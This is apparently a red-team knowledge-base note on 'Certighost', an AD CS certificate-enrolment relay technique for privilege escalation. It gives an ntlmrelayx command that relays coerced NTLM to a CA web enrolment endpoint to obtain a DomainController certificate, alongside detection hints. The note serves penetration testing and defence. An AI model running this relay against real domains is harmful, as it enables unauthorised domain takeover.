---
note_id: AD-4C-16
title: "Certighost"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy]
canvas_node_id: fcf47bd8e3ea
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# Certighost

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`
> **Detection:** Correlate AD CS authorization/configuration changes, CA network access, certificate requests and issuance; no unique CVE event signature is established.

---

### Affected object / attribute
**ADCS enrolment endpoint / coercion path** (2025 research). **Verify against current research before operational use.**

### Concept (deep)
An **ESC8/ESC11-adjacent** chain that abuses certificate enrolment where NTLM is accepted via a coercion path.

### Commands
Same relay skeleton as ESC8/ESC11:
```bash
ntlmrelayx.py -t http://10.10.10.20/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController
```

### Detection
NTLM to CA endpoints; **4886** issued to a machine that did not request it.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Upstream / Prerequisites:** [[AD CS ESC11 (RPC enrollment relay exposure)]] *(CA RPC / relay)*
- **Tools Used:** [[Certipy]]
- **Visual Map:** [[AD.canvas]]
